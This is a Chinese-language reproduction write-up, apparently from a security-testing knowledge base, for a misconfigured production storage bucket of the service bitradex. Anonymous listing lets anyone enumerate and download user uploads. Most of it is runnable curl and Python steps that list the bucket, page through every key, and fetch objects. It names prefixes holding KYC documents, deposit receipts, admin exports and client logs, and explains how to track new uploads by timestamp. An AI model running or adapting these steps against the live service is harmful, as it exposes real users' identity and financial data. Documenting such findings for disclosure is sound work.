# 生产对象桶 bitradex-prod-public 匿名 ListBucket + prefix 枚举用户上传（自定义域 static2.bitradex.mobi）

## 前置条件
- 生产桶 `bitradex-prod-public`，绑定自定义域 `static2.bitradex.mobi`（S3 兼容 / Cloudflare R2 前置）。
- 桶策略/ACL 未限制匿名主体的 `s3:ListBucket` 与 `s3:GetObject`，ListObjectsV2 无需 AK/SK/签名/Cookie。
- 无需任何登录态；纯只读 GET/HEAD 即可完整复现。
- 执行机必须绕过本地代理：`curl.exe --noproxy "*"`，python `requests(trust_env=False)` 或 `ProxyHandler({})`，否则回包可能被改写。
- 主机名易混（同一家族三个静态域）：
  - `static2.bitradex.mobi` → 桶 `bitradex-prod-public`（本条）
  - `static.bitradex.mobi` → 桶 `noahex-prod-public`（KB #618，运营资金导出）
  - `static3.bitradex.mobi` → 403，不可列

## 步骤 1：桶根列举（主判据）
```bash
curl -sk --noproxy '*' -D - "https://static2.bitradex.mobi/?list-type=2&max-keys=1000" -o page1.xml
```
判据（本次实测 200 / 330,826B / `application/xml`）：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/">
  <Name>bitradex-prod-public</Name>
  <KeyCount>1000</KeyCount>
  <MaxKeys>1000</MaxKeys>
  <IsTruncated>true</IsTruncated>
  <NextContinuationToken>12jShZ4KZ4QVZI7fCPMQlThLR+AKliUd66vWkUGxMVG...</NextContinuationToken>
  <Contents><Key>1/user/pub/00024f5f31f24f1c938bd57b775118bf-1781497072644.jpg</Key>
    <LastModified>2026-06-15T04:17:53.000Z</LastModified>
    <ETag>"d982f4e6c9bcf115ed206777a0824757"</ETag>
  </Contents>
  ...
```
也兼容 `?`（不带 list-type=2）的老式 ListBucket 响应。

## 步骤 2：按前缀精确枚举全部用户上传（核心价值）
```bash
curl -sk --noproxy '*' -o pub-p1.xml \
  "https://static2.bitradex.mobi/?list-type=2&max-keys=1000&prefix=1/user/pub/"
```
判据：`<Prefix>1/user/pub/</Prefix>`、`<KeyCount>1000</KeyCount>`、`<IsTruncated>true</IsTruncated>`（本次 357,887B），首条 Key：
```
1/user/pub/00024f5f31f24f1c938bd57b775118bf-1781497072644.jpg
```
Key 结构 = `1/user/pub/` + 32 位十六进制随机串 + `-` + 13 位毫秒时间戳 + `.扩展名`。
- 随机串本意是不可预测，但可整目录列举 ⇒ 不可预测性归零。
- `LastModified` 可直接按时间窗筛（例如只看最近 24h 上传）。

其他同桶可枚举前缀（按需替换 `prefix`）：
| 前缀 | 内容 |
|---|---|
| `1/user/pub/` | 用户上传的公开图片（App accessType=1 落盘），万级规模 |
| `1/user/common/` | KYC 资料 / 充值凭证类图片 |
| `admin/` | 后台运营导入表（xlsx） |
| `app/user/rpt/` | 用户 App 客户端日志 zip 包 |
| `machine-learning-model/` | 风控/量化模型 |
| `excel/` | 运营导出 |

## 步骤 3：翻页拿全量
```bash
TOKEN=$(python -c "import re,urllib.parse;print(urllib.parse.quote(re.search(r'<NextContinuationToken>(.*?)</NextContinuationToken>',open('pub-p1.xml',encoding='utf-8').read()).group(1),safe=''))")
curl -sk --noproxy '*' -o pub-p2.xml \
  "https://static2.bitradex.mobi/?list-type=2&max-keys=1000&prefix=1/user/pub/&continuation-token=$TOKEN"
```
坑：`NextContinuationToken` 必须整段 URL 编码（`/` → `%2F`、`+` → `%2B`），否则 `InvalidArgument`；重复到 `IsTruncated=false`。

## 步骤 4：匿名读取列举到的对象
```bash
# HEAD 看大小与可读性
curl -sk --noproxy '*' -I "https://static2.bitradex.mobi/1/user/pub/00024f5f31f24f1c938bd57b775118bf-1781497072644.jpg"
# HTTP/1.1 200 OK
# Content-Type: application/octet-stream
# Content-Length: 27652
# Accept-Ranges: bytes

# Range 抽样（便宜）
curl -sk --noproxy '*' -r 0-1023 -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://static2.bitradex.mobi/1/user/pub/<Key>"
# 206 1024

# 全量下载
curl -sk --noproxy '*' -o out.bin "https://static2.bitradex.mobi/1/user/pub/<Key>"
```
要点：回读 `Content-Type` 恒为 `application/octet-stream`（服务端统一改写），不能据它判断文件类型，按扩展名/文件魔数判；下载字节数与原对象 `Content-Length` 一致即内容未被篡改。

## 步骤 5：与上传接口拼成完整链
```http
POST /v1/user/private/upload?accessType=1 HTTP/2
Host: app.bitradex.ai
Authorization: Bearer <任意普通用户 accessToken>
device: app
Content-Type: multipart/form-data; boundary=----X
------X
Content-Disposition: form-data; name="file"; filename="t.png"
Content-Type: image/png

<PNG bytes>
------X--
```
```json
{"code":0,"msg":"Success.","data":["https://static2.bitradex.mobi/1/user/pub/<32hex>-<ts>.png"]}
```
回包域名与列桶域名、路径前缀完全一致 ⇒ 该桶就是用户上传落盘目标。配合步骤 2 的 `prefix=1/user/pub/` + `LastModified`，可在任意时刻清点“刚刚有哪些用户上传了什么”，无需知道随机文件名。

## 判据与失败原因
- **成立**：匿名 GET `/?list-type=2&max-keys=1000`（或 `&prefix=1/user/pub/`）返回 200 + `<ListBucketResult><Name>bitradex-prod-public</Name>`，且任一 Key 可匿名 200/206 回读。
- **已修复**：403 `AccessDenied`（桶策略收紧）。
- **端点/桶名错**：404 `NoSuchBucket` —— 换区域或核对自定义域与桶绑定。
- **假阳性**：200 但正文是 SPA 首页 HTML、无 `<ListBucketResult>` ⇒ 静态托管回落，不算可列。
- **翻页失败**：`InvalidArgument` ⇒ continuation-token 未整体 URL 编码。
- **回包异常/为空**：本地代理或 TLS 中间层改写了流量 ⇒ 禁代理重试。

## 写权限边界（防止过度定性）
匿名 `PUT /1/user/pub/x.txt` 返回 403 `<Code>AccessDenied</Code>` —— 该桶只允许匿名列举/读取，不允许匿名写入。本条按“批量枚举 + 匿名读取用户上传内容”的云存储配置缺陷定性，不要写成可写桶。

## 实测记录
- 2026-11-13 07:18 UTC，Windows 执行机 curl.exe `--noproxy "*"` 直连（无任何凭据）：`GET https://static2.bitradex.mobi/` → 200 / 330,826B / `application/xml` / `<Name>bitradex-prod-public</Name>`；`?list-type=2&max-keys=1000&prefix=1/user/pub/` → 200 / 357,887B / 1000 Key / IsTruncated=true；首条 Key 匿名 HEAD → 200 / 27,652B / `application/octet-stream` / `Accept-Ranges: bytes`，Range 0-1023 → 206。
- 原始 finding（task#728 finding 1360，verdict=verified）另记录：`prefix=1/user/pub/` 单页 357,703B / 1000 Key；对我方经 `/v1/user/private/upload?accessType=1` 上传的 1MB 随机字节对象匿名 GET → 200 / 1,048,576B，字节未变。
- 离线资产报告统计该桶 `1/user/pub/` 前缀累计 24,413 个对象（本次未全量翻页，仅确认可无限翻页枚举），同桶 `1/user/common/` 另有约 7,817 个。